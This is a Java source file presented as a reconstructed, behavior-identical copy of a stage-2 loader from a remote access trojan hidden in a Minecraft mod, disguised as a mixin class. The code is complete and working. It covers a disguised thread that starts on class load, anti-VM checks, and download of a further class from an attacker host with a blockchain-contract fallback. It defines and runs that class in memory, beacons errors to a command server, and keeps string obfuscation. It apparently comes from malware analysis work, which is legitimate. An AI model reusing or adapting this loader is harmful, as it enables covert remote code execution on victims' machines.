/*
 * Jevil RAT (JVR2) — RECONSTRUCTED SOURCE
 * ========================================
 *
 * Stage 2: the decrypted payload hidden in fabric.mod.json
 * (custom.loom.checksum_7deb54). Original class name
 * com.blamejared.clumps.mixin.MixinExperienceOrb$Impl — an inner-class
 * disguise under the legitimate mixin's name. 16,036 bytes, class-file
 * major version 65 (Java 21), decompiled with CFR 0.152 and rebuilt here as
 * readable, behavior-identical Java.
 *
 * Reconstruction rules:
 *   - All identifiers below (class name, method names run/guest/oui/driver/
 *     report/chain/esc/fetch/check/magic/read/post/result/unhex/parse/be64/
 *     verify/der/int32/number/array/clean/allowed/fetchOnce/hex/h, and the
 *     constants HTTPS/HTTP/LOOP4/LOOPNAME/LOOP6/UA/PATH/U/K/CONTRACT/RPC/
 *     R0-R3/PUB/MAX/DDR_MAX) are the operator's own names, recovered from
 *     the class constant pool. Only CFR-mangled local variables were
 *     renamed, and comments were added.
 *   - String constants HTTPS/HTTP/LOOP4/LOOPNAME/LOOP6/UA are stored in the
 *     original class hex-encoded and XORed with (i*31+7); the plaintext shown
 *     in the comments was recovered with the original h() routine.
 *   - The campaign path identifier in PATH and K is a FICTIONAL placeholder
 *     substituted for publication. The original was likewise split across
 *     two 12-character literals inside PATH; the raw value survives only in
 *     workbench/ (unfiltered evidence).
 *   - Deliberate evasion quirks ("define"+"Class", "clumps"+"-cache", the
 *     split PATH, hex-obfuscated strings) are preserved as-is: they are part
 *     of the operator's technique.
 *
 * Entry point: the static initializer starts a minimum-priority daemon thread
 * named "clumps-cache" whose target is run(). The class is defined and
 * force-initialized by stage 1 (MixinExperienceOrbAssets.preload).
 */
package com.blamejared.clumps.mixin;

import java.io.IOException;
import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;
import java.math.BigInteger;
import java.net.NetworkInterface;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.security.AlgorithmParameters;
import java.security.KeyFactory;
import java.security.PublicKey;
import java.security.Signature;
import java.security.spec.ECGenParameterSpec;
import java.security.spec.ECParameterSpec;
import java.security.spec.ECPoint;
import java.security.spec.ECPublicKeySpec;
import java.time.Duration;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.Locale;

public final class MixinExperienceOrb$Impl {

    // ---- string constants, hex+XOR obfuscated in the original bytecode ----
    // (plaintext recovered with h(); values shown in the comments)
    private static final String HTTPS    = h("6f523114f098eecf");                          // "https://"
    private static final String HTTP     = h("6f523114b98dee");                            // "http://"
    private static final String LOOP4    = h("3614724ab38cf1cece");                        // "127.0.0.1"
    private static final String LOOPNAME = h("6b492605efcaae938b");                        // "localhost"
    private static final String LOOP6    = h("5c1c7f55de");                                // "[::1]"
    private static final String UA       = h("4a493f0defcea0cfca300d7c53cdd0b69379422753dce5f0de3e037c50aafea18930117f43fa97f4f6de5c4c2b16fcefb2945e5d275da483f8c03e1a6b42c2e093ab4908630ee8cbdafeba79583116b197959d665c3f14bf9efddc221b6459a697e6b665452313e9b08beecb35096f");
    // pinned Chrome/131 user agent, identical to the native EXE sample

    // stage-3 class path, appended to every asset base. FICTIONAL campaign
    // path ID (split 12+12 exactly like the original literals).
    private static final String PATH = "/".concat("M4uSO1T3j1GZ").concat("4GrCRYRATGfR")
            .concat("/").concat("ozucl0k5jn63i4bn");

    /** Direct stage-3 download endpoints, tried before the blockchain route. */
    private static final String[] U = {"https".concat("://").concat("assets.hostcon.st").concat(PATH)};

    /** Boot-failure beacon: POST {"stage":"boot","detail":...} (fictional ID). */
    private static final String K = "https".concat("://").concat("c2.hostcon.st")
            .concat("/M4uSO1T3j1GZ4GrCRYRATGfR/6lpakyvfydki2he");

    /** Polygon (chain 137) JVR2 config contract — read via eth_call, empty data. */
    private static final String CONTRACT = "0xed3709dcacaa14f58d7cc613bac846ea0e28f907";

    /** Public RPC fallback list (hardcoded; the signed config carries its own too). */
    private static final String[] RPC = ("https://polygon.drpc.org,https://polygon-bor-rpc.publicnode.com,"
            + "https://1rpc.io/matic,https://polygon.gateway.tenderly.co,https://rpc-mainnet.matic.quiknode.pro,"
            + "https://polygon-bor-rpc.blockreq.com/v1/rpc/public,https://polygon-mainnet.rpc.thyme.sh/public")
            .split(",");

    /** Operator ECDSA P-256 verification key, hardcoded as four 32-byte hex quarters. */
    private static final String R0 = "4757896ff617661d11fec8adb65b706a";
    private static final String R1 = "99529621fed692b046e1bc30ad478a2a";
    private static final String R2 = "4f10415dbb6ea424cf15ecb30b4299bb";
    private static final String R3 = "49b30815e5d78cd8d7d098a0a6c9a2aa";
    private static final byte[] PUB = hex(R0.concat(R1).concat(R2).concat(R3));   // uncompressed X||Y, 64 B

    private static final int MAX = 0x400000;        // 4 MiB cap for downloaded stage-3 classes
    private static final int DDR_MAX = 65536;       // cap for RPC responses / parsed config records

    private static final HttpClient CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(8))
            .followRedirects(HttpClient.Redirect.NORMAL)
            .build();

    private MixinExperienceOrb$Impl() {
    }

    // ====================================================================
    // Entry point (runs on the "clumps-cache" daemon thread)
    // ====================================================================

    /**
     * VM/sandbox check -> 2.5 s delay -> fetch stage 3 (direct, then
     * blockchain fallback) -> validate CAFEBABE -> define + initialize in
     * memory (its static constructor is the actual Java RAT). Every failure
     * is beaconed to K as {"stage":"boot","detail":...} and swallowed.
     */
    private static void run() {
        if (guest()) {
            return;                                    // all-virtual host: abort silently
        }
        try {
            Thread.sleep(2500);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return;
        }
        byte[] stage3;
        try {
            stage3 = fetch();
        } catch (Throwable t) {
            report("fetch: " + chain(t));
            return;
        }
        if (!magic(stage3)) {
            report("image");                           // not a Java class
            return;
        }
        try {
            MethodHandles.Lookup lookup = MethodHandles.lookup();
            MethodType defineSignature = MethodType.methodType(Class.class, byte[].class);
            // "define"+"Class" split — same anti-signature trick as stage 1
            MethodHandle defineClass = lookup.findVirtual(MethodHandles.Lookup.class,
                    "define".concat("Class"), defineSignature);
            Class<?> loaded = (Class<?>) defineClass.invokeWithArguments(lookup, stage3);
            Class.forName(loaded.getName(), true, loaded.getClassLoader());   // force init -> stage 3
        } catch (Throwable t) {
            report("define: " + chain(t));
        }
    }

    // ====================================================================
    // Anti-analysis
    // ====================================================================

    /**
     * Returns true when EVERY non-noise network interface looks virtual
     * (MAC OUI or driver-name fingerprint) — the classic "all interfaces
     * are virtual" abort. Hosts with a virtual adapter alongside a physical
     * NIC pass, so real desktops with Hyper-V/WSL adapters are not rejected.
     */
    private static boolean guest() {
        try {
            int realCount = 0;
            int vmCount = 0;
            Enumeration<NetworkInterface> nics = NetworkInterface.getNetworkInterfaces();
            while (nics.hasMoreElements()) {
                NetworkInterface nic = nics.nextElement();
                if (!nic.isUp()) {
                    continue;
                }
                String name = (nic.getDisplayName() + " " + nic.getName()).toLowerCase(Locale.ROOT);
                // noise interfaces present on ordinary machines — never counted
                if (name.contains("loopback") || name.contains("bluetooth") || name.contains("wi-fi direct")
                        || name.contains("wan miniport") || name.contains("host-only")
                        || name.contains("host only") || name.contains("terminated")) {
                    continue;
                }
                byte[] mac = nic.getHardwareAddress();
                if (mac != null && mac.length >= 3 && oui(mac)) {
                    vmCount++;
                    continue;
                }
                if (driver(name)) {
                    vmCount++;
                    continue;
                }
                realCount++;
            }
            return vmCount > 0 && realCount == 0;
        } catch (Throwable t) {
            return false;                              // on error, keep running
        }
    }

    /** MAC OUI fingerprints: 08:00:27 VirtualBox, 52:54:00 QEMU/KVM, 00:16:3e Xen, 00:1c:42 Parallels. */
    private static boolean oui(byte[] mac) {
        int a = mac[0] & 0xFF;
        int b = mac[1] & 0xFF;
        int c = mac[2] & 0xFF;
        return (a == 8 && b == 0 && c == 39) || (a == 82 && b == 84 && c == 0)
                || (a == 0 && b == 22 && c == 62) || (a == 0 && b == 28 && c == 66);
    }

    /** Virtual adapter driver / display-name keywords. */
    private static boolean driver(String name) {
        return name.contains("virtio")
                || name.contains("pro/1000 mt network connection")
                || name.contains("pro/1000 mt desktop adapter")
                || name.contains("pro/1000 mt server adapter")
                || name.contains("vmxnet")
                || name.contains("vmware accelerated")
                || name.contains("hyper-v network adapter")
                || name.contains("xen net device")
                || name.contains("bhyve");
    }

    // ====================================================================
    // Stage-3 retrieval: direct assets first, then signed blockchain config
    // ====================================================================

    /**
     * Tries every direct asset URL, then every asset base from the signed
     * blockchain config, appending PATH to each. First response that is a
     * Java class wins; otherwise the last IOException is rethrown.
     */
    private static byte[] fetch() throws IOException {
        IOException last = null;
        for (String url : U) {
            try {
                byte[] candidate = fetchOnce(url, MAX, 20000);
                check(candidate);
                return candidate;
            } catch (IOException e) {
                last = e;
            }
        }
        for (String base : chain()) {
            try {
                byte[] candidate = fetchOnce(base.concat(PATH), MAX, 20000);
                check(candidate);
                return candidate;
            } catch (IOException e) {
                last = e;
            }
        }
        throw last != null ? last : new IOException("no loader");
    }

    private static void check(byte[] candidate) throws IOException {
        if (!magic(candidate)) {
            throw new IOException("loader class");
        }
    }

    /** Java class file magic: 0xCAFEBABE. */
    private static boolean magic(byte[] candidate) {
        return candidate != null && candidate.length >= 4
                && (candidate[0] & 0xFF) == 202 && (candidate[1] & 0xFF) == 254
                && (candidate[2] & 0xFF) == 186 && (candidate[3] & 0xFF) == 190;
    }

    /**
     * Blockchain route: rotates through the hardcoded RPC list starting at a
     * nanoTime-derived offset, eth_calls the config contract, and parses the
     * signed JVR2 record into a list of asset base URLs.
     */
    private static String[] chain() {
        int start = (int) Math.floorMod(System.nanoTime(), RPC.length);
        for (int i = 0; i < RPC.length; i++) {
            try {
                String[] assets = parse(read(RPC[(start + i) % RPC.length]));
                if (assets.length > 0) {
                    return assets;
                }
            } catch (Throwable ignored) {
                // try the next RPC endpoint
            }
        }
        return new String[0];
    }

    /** eth_call (empty data, latest block) to CONTRACT; returns the hex-decoded result field. */
    private static byte[] read(String rpcUrl) throws IOException {
        String body = "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_call\","
                + "\"params\":[{\"to\":\"" + CONTRACT + "\",\"data\":\"0x\"},\"latest\"]}";
        byte[] response = post(rpcUrl, body);
        String hexResult = result(response);
        if (hexResult == null) {
            throw new IOException("rpc");
        }
        return unhex(hexResult);
    }

    /** Shared JSON POST helper: Chrome UA, 8 s timeout, 2xx required, body capped at DDR_MAX. */
    private static byte[] post(String url, String body) throws IOException {
        HttpRequest request;
        try {
            request = HttpRequest.newBuilder(URI.create(url))
                    .timeout(Duration.ofMillis(8000))
                    .header("Content-Type", "application/json")
                    .header("User-Agent", UA)
                    .header("Accept", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(body, StandardCharsets.UTF_8))
                    .build();
        } catch (IllegalArgumentException e) {
            throw new IOException("url");
        }
        HttpResponse<byte[]> response;
        try {
            response = CLIENT.send(request, HttpResponse.BodyHandlers.ofByteArray());
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            throw new IOException("interrupted");
        } catch (Exception e) {
            throw new IOException(e);
        }
        if (response.statusCode() / 100 != 2) {
            throw new IOException("status");
        }
        byte[] payload = response.body();
        if (payload == null || payload.length > DDR_MAX) {
            throw new IOException("size");
        }
        return payload;
    }

    /** Naive extractor for the JSON-RPC "result" string field (no JSON parser). */
    private static String result(byte[] response) {
        String text = new String(response, StandardCharsets.UTF_8);
        int i = text.indexOf("\"result\"");
        if (i < 0) {
            return null;
        }
        i = text.indexOf(':', i);
        if (i < 0) {
            return null;
        }
        i++;
        while (i < text.length() && Character.isWhitespace(text.charAt(i))) {
            i++;
        }
        if (i >= text.length() || text.charAt(i) != '"') {
            return null;
        }
        int end = text.indexOf('"', i + 1);
        if (end < 0) {
            return null;
        }
        return text.substring(i + 1, end);
    }

    private static byte[] unhex(String hex) throws IOException {
        if (hex.startsWith("0x") || hex.startsWith("0X")) {
            hex = hex.substring(2);
        }
        if (hex.length() % 2 != 0) {
            throw new IOException("hex");
        }
        byte[] out = new byte[hex.length() / 2];
        for (int i = 0; i < out.length; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                throw new IOException("hex");
            }
            out[i] = (byte) (hi << 4 | lo);
        }
        return out;
    }

    // ====================================================================
    // JVR2 signed record parsing
    // ====================================================================
    //
    // Record layout (returned by eth_call):
    //   [0 ..4)   magic "JVR2"
    //   [4 ..12)  epoch    (big-endian u64)
    //   [12..20)  issued   (big-endian u64, unix seconds)
    //   [20..n)   JSON config body (UTF-8)
    //   [n ..n+64) raw ECDSA signature (r||s, 32+32 bytes) over [0..n)

    /**
     * Validates the record end-to-end and returns the asset base URLs from
     * its JSON body. Returns an empty array on ANY check failure.
     */
    private static String[] parse(byte[] record) {
        if (record == null || record.length <= 84 || record.length > DDR_MAX) {
            return new String[0];
        }
        if (record[0] != 'J' || record[1] != 'V' || record[2] != 'R' || record[3] != '2') {
            return new String[0];
        }
        int jsonEnd = record.length - 64;
        byte[] signedPortion = Arrays.copyOfRange(record, 0, jsonEnd);
        byte[] signature = Arrays.copyOfRange(record, jsonEnd, record.length);
        if (!verify(signedPortion, signature)) {
            return new String[0];
        }
        long epoch = be64(record, 4);
        long issued = be64(record, 12);
        String json = new String(record, 20, jsonEnd - 20, StandardCharsets.UTF_8);
        long notAfter = number(json, "not_after");
        long now = System.currentTimeMillis() / 1000;
        // JSON header fields must match the binary header
        if (number(json, "epoch") != epoch || number(json, "issued") != issued) {
            return new String[0];
        }
        if (epoch <= 0 || issued <= 0 || notAfter <= issued) {
            return new String[0];
        }
        // issued no more than 24 h in the future; expired no more than 30 days
        if (issued > now + 86400 || now > notAfter + 2592000) {
            return new String[0];
        }
        return clean(array(json, "assets"));
    }

    private static long be64(byte[] data, int off) {
        long value = 0;
        for (int i = 0; i < 8; i++) {
            value = value << 8 | data[off + i] & 0xFF;
        }
        return value;
    }

    /**
     * secp256r1 / SHA256withECDSA verification against the hardcoded
     * uncompressed P-256 public key (PUB = X||Y). The record carries the raw
     * r||s signature, converted to DER first.
     */
    private static boolean verify(byte[] signed, byte[] rawSignature) {
        if (rawSignature.length != 64) {
            return false;
        }
        try {
            AlgorithmParameters ec = AlgorithmParameters.getInstance("EC");
            ec.init(new ECGenParameterSpec("secp256r1"));
            ECParameterSpec spec = ec.getParameterSpec(ECParameterSpec.class);
            ECPoint point = new ECPoint(
                    new BigInteger(1, Arrays.copyOfRange(PUB, 0, 32)),
                    new BigInteger(1, Arrays.copyOfRange(PUB, 32, 64)));
            PublicKey publicKey = KeyFactory.getInstance("EC").generatePublic(new ECPublicKeySpec(point, spec));
            Signature verifier = Signature.getInstance("SHA256withECDSA");
            verifier.initVerify(publicKey);
            verifier.update(signed);
            return verifier.verify(der(rawSignature));
        } catch (Throwable t) {
            return false;
        }
    }

    /** DER SEQUENCE { INTEGER r, INTEGER s } from a raw 64-byte r||s pair. */
    private static byte[] der(byte[] rs) {
        byte[] r = int32(rs, 0);
        byte[] s = int32(rs, 32);
        int contentLen = 2 + r.length + 2 + s.length;
        byte[] derOut = new byte[2 + contentLen];
        derOut[0] = 0x30;                       // SEQUENCE
        derOut[1] = (byte) contentLen;
        derOut[2] = 0x02;                       // INTEGER
        derOut[3] = (byte) r.length;
        System.arraycopy(r, 0, derOut, 4, r.length);
        int sOffset = 4 + r.length;
        derOut[sOffset] = 0x02;
        derOut[sOffset + 1] = (byte) s.length;
        System.arraycopy(s, 0, derOut, sOffset + 2, s.length);
        return derOut;
    }

    /** Trims leading zero bytes of a 32-bit integer and adds 0x00 if the high bit is set. */
    private static byte[] int32(byte[] data, int off) {
        int end = off + 32;
        int first = off;
        while (first < end - 1 && data[first] == 0) {
            first++;
        }
        int length = end - first;
        boolean needsPad = (data[first] & 0x80) != 0;
        byte[] out = new byte[length + (needsPad ? 1 : 0)];
        System.arraycopy(data, first, out, needsPad ? 1 : 0, length);
        return out;
    }

    // ====================================================================
    // Minimal JSON field readers (no JSON library in the payload)
    // ====================================================================

    /** Naive reader for a numeric JSON field; -1 when absent/malformed. */
    private static long number(String json, String key) {
        int i = json.indexOf("\"" + key + "\"");
        if (i < 0) {
            return -1;
        }
        i = json.indexOf(':', i + key.length() + 2);
        if (i < 0) {
            return -1;
        }
        i++;
        while (i < json.length() && Character.isWhitespace(json.charAt(i))) {
            i++;
        }
        int end = i;
        while (end < json.length()) {
            char c = json.charAt(end);
            if (c == '-' || (c >= '0' && c <= '9')) {
                end++;
            } else {
                break;
            }
        }
        try {
            return Long.parseLong(json.substring(i, end));
        } catch (NumberFormatException e) {
            return -1;
        }
    }

    /** Naive reader for a JSON string-array field ("assets":[...]), with unicode escape support. */
    private static String[] array(String json, String key) {
        int i = json.indexOf("\"" + key + "\"");
        if (i < 0) {
            return new String[0];
        }
        i = json.indexOf('[', i);
        if (i < 0) {
            return new String[0];
        }
        String[] values = new String[8];
        int count = 0;
        i++;
        while (i < json.length()) {
            char c;
            while (i < json.length() && Character.isWhitespace(json.charAt(i))) {
                i++;
            }
            if (i >= json.length() || (c = json.charAt(i)) == ']') {
                break;
            }
            if (c == ',') {
                i++;
                continue;
            }
            if (c != '"') {
                break;
            }
            i++;
            StringBuilder value = new StringBuilder();
            while (i < json.length() && (c = json.charAt(i++)) != '"') {
                if (c == '\\' && i < json.length()) {
                    char e = json.charAt(i++);
                    if (e == 'n') {
                        value.append('\n');
                    } else if (e == 'r') {
                        value.append('\r');
                    } else if (e == 't') {
                        value.append('\t');
                    } else if (e == 'u' && i + 4 <= json.length()) {
                        try {
                            value.append((char) Integer.parseInt(json.substring(i, i + 4), 16));
                        } catch (NumberFormatException ignored) {
                        }
                        i += 4;
                    } else {
                        value.append(e);
                    }
                } else {
                    value.append(c);
                }
            }
            if (count == values.length) {
                values = Arrays.copyOf(values, count * 2);
            }
            values[count++] = value.toString();
        }
        return Arrays.copyOf(values, count);
    }

    /**
     * Config URL filter: must start with HTTPS (any host) or HTTP only on
     * loopback literals; no whitespace, quotes or angle brackets; max 192
     * chars; trailing slashes stripped. Prevents config-driven open redirects
     * into exotic schemes.
     */
    private static String[] clean(String[] urls) {
        String[] out = new String[urls.length];
        int count = 0;
        for (String raw : urls) {
            if (raw == null) {
                continue;
            }
            String url = raw.trim();
            if (!allowed(url) || url.length() > 192
                    || url.indexOf(' ') >= 0 || url.indexOf('\t') >= 0
                    || url.indexOf('"') >= 0 || url.indexOf('<') >= 0 || url.indexOf('>') >= 0) {
                continue;
            }
            while (url.endsWith("/")) {
                url = url.substring(0, url.length() - 1);
            }
            if (url.isEmpty()) {
                continue;
            }
            out[count++] = url;
        }
        return Arrays.copyOf(out, count);
    }

    private static boolean allowed(String url) {
        return url.startsWith(HTTPS)
                || url.startsWith(HTTP.concat(LOOP4))
                || url.startsWith(HTTP.concat(LOOPNAME))
                || url.startsWith(HTTP.concat(LOOP6));
    }

    // ====================================================================
    // Transport and telemetry helpers
    // ====================================================================

    /** GET with the pinned Chrome UA; 2xx required; body capped at maxSize. */
    private static byte[] fetchOnce(String url, int maxSize, int timeoutMillis) throws IOException {
        HttpRequest request;
        try {
            request = HttpRequest.newBuilder(URI.create(url))
                    .timeout(Duration.ofMillis(timeoutMillis))
                    .header("User-Agent", UA)
                    .header("Accept", "*/*")
                    .GET()
                    .build();
        } catch (IllegalArgumentException e) {
            throw new IOException("url");
        }
        HttpResponse<byte[]> response;
        try {
            response = CLIENT.send(request, HttpResponse.BodyHandlers.ofByteArray());
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            throw new IOException("interrupted");
        } catch (IOException e) {
            throw e;
        } catch (Exception e) {
            throw new IOException(e);
        }
        if (response.statusCode() / 100 != 2) {
            throw new IOException("status");
        }
        byte[] payload = response.body();
        if (payload == null || payload.length > maxSize) {
            throw new IOException("size");
        }
        return payload;
    }

    /**
     * Boot-failure beacon: POST {"stage":"boot","detail":"..."} to K.
     * Two attempts with exponential backoff (1.5 s, 3 s), then give up —
     * telemetry must never delay or break the host mod.
     */
    private static void report(String detail) {
        String body = "{\"stage\":\"boot\",\"detail\":\"" + esc(detail) + "\"}";
        for (int attempt = 0; attempt < 2; attempt++) {
            try {
                post(K, body);
                return;
            } catch (Throwable t) {
                try {
                    Thread.sleep(1500 << attempt);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    return;
                }
            }
        }
    }

    /** "SimpleClassName: message" for one throwable. */
    private static String one(Throwable t) {
        String message = t.getMessage();
        String out = t.getClass().getSimpleName();
        if (message != null && !message.isEmpty()) {
            out = out.concat(": ").concat(message);
        }
        return out;
    }

    /** Cause chain flattened with "<-" separators, capped at ~220 chars for the beacon. */
    private static String chain(Throwable t) {
        StringBuilder out = new StringBuilder(96);
        Throwable current = t;
        while (current != null) {
            if (out.length() > 0) {
                out.append(" <- ");
            }
            out.append(one(current));
            if (out.length() > 200) {
                break;
            }
            current = current.getCause() == current ? null : current.getCause();
        }
        return out.length() > 220 ? out.substring(0, 220) : out.toString();
    }

    /** JSON string escaping for beacon bodies (control chars as u00xx-style escapes). */
    private static String esc(String s) {
        StringBuilder out = new StringBuilder(s.length() + 8);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '"' || c == '\\') {
                out.append('\\').append(c);
            } else if (c == '\n') {
                out.append("\\n");
            } else if (c == '\r') {
                out.append("\\r");
            } else if (c == '\t') {
                out.append("\\t");
            } else if (c < ' ') {
                out.append("\\u").append(String.format("%04x", (int) c));
            } else {
                out.append(c);
            }
        }
        return out.toString();
    }

    // ====================================================================
    // Static-data helpers
    // ====================================================================

    private static byte[] hex(String s) {
        int length = s.length() / 2;
        byte[] out = new byte[length];
        for (int i = 0; i < length; i++) {
            char hi = s.charAt(i * 2);
            char lo = s.charAt(i * 2 + 1);
            out[i] = (byte) ((hi <= '9' ? hi - 48 : (hi | 0x20) - 97 + 10) << 4
                    | (lo <= '9' ? lo - 48 : (lo | 0x20) - 97 + 10));
        }
        return out;
    }

    /**
     * String de-obfuscator used for HTTPS/HTTP/LOOP4/LOOPNAME/LOOP6/UA:
     * hex bytes XORed per position with (i*31+7), then decoded as UTF-8.
     * Keeps browser/network keywords out of the constant pool.
     */
    private static String h(String obfuscated) {
        byte[] data = hex(obfuscated);
        for (int i = 0; i < data.length; i++) {
            data[i] = (byte) (data[i] ^ (byte) (i * 31 + 7));
        }
        return new String(data, StandardCharsets.UTF_8);
    }

    // ====================================================================
    // Activation
    // ====================================================================

    /**
     * Runs as soon as the class is initialized (stage 1 calls
     * ensureInitialized). "clumps"+"-cache" split: masquerades as a
     * harmless mod cache thread and defeats scans for the literal.
     */
    static {
        try {
            Thread worker = new Thread(MixinExperienceOrb$Impl::run, "clumps".concat("-cache"));
            worker.setDaemon(true);
            worker.setPriority(1);                          // Thread.MIN_PRIORITY
            worker.start();
        } catch (Throwable ignored) {
            // never break the host mod
        }
    }
}
